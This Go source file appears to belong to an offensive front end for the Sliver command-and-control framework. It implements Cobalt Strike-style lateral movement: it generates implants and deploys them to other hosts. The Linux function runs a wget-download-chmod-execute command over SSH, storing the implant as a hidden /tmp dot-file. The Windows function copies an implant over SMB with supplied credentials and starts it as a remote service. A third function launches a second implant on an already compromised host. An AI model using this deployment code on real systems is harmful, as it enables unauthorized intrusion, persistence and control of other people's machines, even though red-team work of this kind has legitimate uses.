package app

import (
	"fmt"
	"strings"
	"time"

	"github.com/bishopfox/sliver/protobuf/commonpb"
	"github.com/bishopfox/sliver/protobuf/sliverpb"
)

// ─── Auto-Generate Implants (CS spawn/jump style) ─────────────────────────────

// ScriptSpawnLinux generates a fresh Linux beacon from a listener and deploys via SSH.
// Like CS: "jump ssh <target> <listener>" → new beacon appears.
func (a *App) ScriptSpawnLinux(sessionID, targetHost string, targetPort int, user, pass, listenerURL string) ScriptResult {
	client, err := a.requireClient()
	if err != nil {
		return ScriptResult{Error: err.Error()}
	}
	if targetPort == 0 {
		targetPort = 22
	}
	if listenerURL == "" {
		return ScriptResult{Error: a.uiText("Provide listener C2 URL (e.g. mtls://192.168.50.30:8443 or http://10.10.10.1:8080)", "请提供监听器 C2 URL（例如 mtls://192.168.50.30:8443 或 http://10.10.10.1:8080）")}
	}
	a.audit.log("script-spawn-linux", sessionID, fmt.Sprintf("→ %s@%s via %s", user, targetHost, listenerURL))

	if warn := a.checkListenerPorts([]string{listenerURL}); warn != "" {
		return ScriptResult{Error: warn}
	}

	// Generate a fresh implant
	implantData, implantName, err := a.autoGenerate("linux", "amd64", listenerURL, true)
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("generation failed: %v", "生成失败：%v"), err)}
	}

	// Upload to pivot
	remotePath := "/tmp/." + implantName
	if _, err := client.RPC.Upload(a.ctx, &sliverpb.UploadReq{
		Path: remotePath, Data: implantData, IsIOC: false,
		Request: &commonpb.Request{SessionID: sessionID},
	}); err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("upload to pivot failed: %v", "上传到 Pivot 失败：%v"), err)}
	}
	_, _ = client.RPC.Chmod(a.ctx, &sliverpb.ChmodReq{
		Path: remotePath, FileMode: "0755",
		Request: &commonpb.Request{SessionID: sessionID},
	})

	// Serve from pivot
	pivotIP, iperr := a.getPivotInternalIP(sessionID)
	if iperr != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("cannot determine pivot IP: %v", "无法确定 Pivot IP：%v"), iperr)}
	}
	httpPort := pivotHTTPPort()
	_, _ = a.executeShellCmd(sessionID, pivotServeCmd(httpPort))
	time.Sleep(2 * time.Second)

	// SSH to target: download + run
	deployCmd := fmt.Sprintf("wget -q http://%s:%d/%s -O /tmp/.%s && chmod +x /tmp/.%s && /tmp/.%s &",
		pivotIP, httpPort, implantName, implantName, implantName, implantName)

	resp, err := client.RPC.RunSSHCommand(a.ctx, &sliverpb.SSHCommandReq{
		Username: user, Hostname: targetHost, Port: uint32(targetPort),
		Password: pass, Command: deployCmd,
		Request: &commonpb.Request{SessionID: sessionID},
	})

	out := ""
	if resp != nil {
		out = resp.StdOut + resp.StdErr
	}
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("deploy failed: %v\n%s", "部署失败：%v\n%s"), err, out)}
	}
	return ScriptResult{Success: true, Output: fmt.Sprintf(a.uiText("[+] Spawned beacon on %s@%s\n[+] C2: %s\n[+] A new beacon will appear in the GUI shortly.\n%s", "[+] 已在 %s@%s 上生成信标\n[+] C2：%s\n[+] 新信标很快会出现在 GUI 中。\n%s"), user, targetHost, listenerURL, out)}
}

// ScriptSpawnWindows generates a fresh Windows beacon and deploys via PsExec-style.
// Like CS: "jump psexec64 <target> <listener>" → new beacon appears.
func (a *App) ScriptSpawnWindows(sessionID, targetHost string, targetPort int, user, pass, listenerURL string) ScriptResult {
	client, err := a.requireClient()
	if err != nil {
		return ScriptResult{Error: err.Error()}
	}
	if listenerURL == "" {
		return ScriptResult{Error: a.uiText("Provide listener C2 URL (e.g. mtls://10.10.10.1:8443 or http://10.10.10.1:8080)", "请提供监听器 C2 URL（例如 mtls://10.10.10.1:8443 或 http://10.10.10.1:8080）")}
	}
	a.audit.log("script-spawn-windows", sessionID, fmt.Sprintf("→ %s@%s via %s", user, targetHost, listenerURL))

	if warn := a.checkListenerPorts([]string{listenerURL}); warn != "" {
		return ScriptResult{Error: warn}
	}

	// Generate a fresh Windows implant
	implantData, implantName, err := a.autoGenerate("windows", "amd64", listenerURL, true)
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("generation failed: %v", "生成失败：%v"), err)}
	}

	// Upload to current session (the pivot)
	localRemote := `C:\Windows\Temp\` + implantName + ".exe"
	if _, err := client.RPC.Upload(a.ctx, &sliverpb.UploadReq{
		Path: localRemote, Data: implantData, IsIOC: false,
		Request: &commonpb.Request{SessionID: sessionID},
	}); err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("upload to pivot failed: %v", "上传到 Pivot 失败：%v"), err)}
	}

	// Copy to target via SMB + create service + start
	targetRemote := `C:\Windows\Temp\` + implantName + ".exe"
	svcName := "Svc" + implantName[:6]
	cmds := []string{
		fmt.Sprintf(`net use \\%s\C$ /user:"%s" "%s"`, targetHost, user, pass),
		fmt.Sprintf(`copy /Y "%s" "\\%s\C$\Windows\Temp\%s.exe"`, localRemote, targetHost, implantName),
		fmt.Sprintf(`sc \\%s create %s binpath= "%s" start= demand`, targetHost, svcName, targetRemote),
		fmt.Sprintf(`sc \\%s start %s`, targetHost, svcName),
	}
	output, ferr := a.executeShellCmd(sessionID, strings.Join(cmds, " & "))
	if ferr != nil {
		return ScriptResult{Error: ferr.Error(), Output: output}
	}

	return ScriptResult{Success: true, Output: fmt.Sprintf(a.uiText("[+] Spawned on %s via PsExec\n[+] Service: %s\n[+] C2: %s\n[+] New beacon incoming...\n%s", "[+] 已通过 PsExec 在 %s 上生成\n[+] 服务：%s\n[+] C2：%s\n[+] 新信标即将回连…\n%s"), targetHost, svcName, listenerURL, output)}
}

// ─── Spawn (local — like CS "spawn x64 http") ────────────────────────────────

// ScriptSpawnLocal generates a new implant and runs it on the CURRENT session's host.
// No credentials needed — you already have access. Gets you a second callback
// on a different listener/protocol.
//
// Usage from console: spawn <os> <arch> <profile_name>
//
//	spawn windows x64 my-http-profile
//	spawn linux x64 my-mtls-profile
func (a *App) ScriptSpawnLocal(sessionID, targetOS, arch, profileName string) ScriptResult {
	client, err := a.requireClient()
	if err != nil {
		return ScriptResult{Error: err.Error()}
	}
	a.audit.log("script-spawn-local", sessionID, fmt.Sprintf("%s/%s %s", targetOS, arch, profileName))

	if _, serr := a.requireSession(sessionID); serr != nil {
		return ScriptResult{Error: serr.Error()}
	}

	if profileName == "" {
		return ScriptResult{Error: a.uiText("Profile name required.\n\nCreate a profile first:\n  1. GUI → Profiles panel → Create\n  2. Or Server console: profiles new --mtls 10.10.10.1:8443 --os windows --arch amd64 --beacon --name my-profile\n\nThen: spawn windows x64 my-profile", "配置名称不能为空。\n\n请先创建配置：\n  1. GUI → “配置”面板 → 创建\n  2. 或在服务器控制台中执行：profiles new --mtls 10.10.10.1:8443 --os windows --arch amd64 --beacon --name my-profile\n\n然后执行：spawn windows x64 my-profile")}
	}

	// Resolve OS
	if targetOS == "" {
		targetOS = "windows"
	}
	if arch == "" {
		arch = "amd64"
	}
	switch arch {
	case "x64", "64":
		arch = "amd64"
	case "x86", "32":
		arch = "386"
	}

	// Pre-flight: make sure the profile's C2 actually has a live listener behind
	// it. Without this the implant is happily generated + run but silently never
	// checks in (dead port, or a stale server with a mismatched CA → the beacon
	// gets "x509: certificate signed by unknown authority" and never appears).
	if warn := a.checkProfileListener(profileName); warn != "" {
		return ScriptResult{Error: warn}
	}

	// Generate the implant from the profile
	implantData, implantName, err := a.autoGenerate(targetOS, arch, profileName, true)
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("generation failed: %v", "生成失败：%v"), err)}
	}

	// Upload to the current session
	var remotePath string
	if targetOS == "windows" {
		remotePath = `C:\Windows\Temp\` + implantName + ".exe"
	} else {
		remotePath = "/tmp/." + implantName
	}

	_, err = client.RPC.Upload(a.ctx, &sliverpb.UploadReq{
		Path:    remotePath,
		Data:    implantData,
		IsIOC:   false,
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("upload failed: %v", "上传失败：%v"), err)}
	}

	// Make executable (Linux)
	if targetOS != "windows" {
		_, _ = client.RPC.Chmod(a.ctx, &sliverpb.ChmodReq{
			Path: remotePath, FileMode: "0755",
			Request: &commonpb.Request{SessionID: sessionID},
		})
	}

	// Execute it
	var execPath string
	var execArgs []string
	if targetOS == "windows" {
		execPath = remotePath
		execArgs = []string{}
	} else {
		execPath = "/bin/sh"
		execArgs = []string{"-c", remotePath + " &"}
	}

	// Snapshot existing agents so we can detect the new one after execution.
	before := a.snapshotAgentIDs()

	_, err = client.RPC.Execute(a.ctx, &sliverpb.ExecuteReq{
		Path:    execPath,
		Args:    execArgs,
		Output:  false,
		Request: &commonpb.Request{SessionID: sessionID},
	})
	if err != nil {
		return ScriptResult{Error: fmt.Sprintf(a.uiText("execution failed: %v", "执行失败：%v"), err)}
	}

	a.UpdateKillChain("access")
	if sess, e := a.requireSession(sessionID); e == nil {
		a.AddIOC(sess.Hostname, "file", remotePath, fmt.Sprintf("Spawned %s/%s (%s)", targetOS, arch, profileName))
	}

	// Verify it actually checked in rather than claiming "will appear shortly".
	newAgent := a.waitForNewAgent(before, 12*time.Second)
	if newAgent != "" {
		return ScriptResult{
			Success: true,
			Output: fmt.Sprintf(a.uiText("[+] Spawned %s/%s from profile '%s'\n[+] Path: %s\n[+] Checked in: %s", "[+] 已生成 %s/%s（配置 '%s'）\n[+] 路径：%s\n[+] 已回连：%s"),
				targetOS, arch, profileName, remotePath, newAgent),
		}
	}
	return ScriptResult{
		Success: true,
		Output: fmt.Sprintf(a.uiText("[+] Spawned %s/%s from profile '%s'\n[+] Path: %s\n[!] No check-in within 12s. If this profile is a beacon, wait for its check-in interval. Otherwise verify the listener is up and matches the profile's C2, and that AV isn't blocking the implant.", "[+] 已生成 %s/%s（配置 '%s'）\n[+] 路径：%s\n[!] 12 秒内未回连。如果该配置是信标，请等待其回连间隔；否则请确认监听器正在运行且与配置的 C2 匹配，并检查 AV 是否阻止了植入体。"),
			targetOS, arch, profileName, remotePath),
	}
}
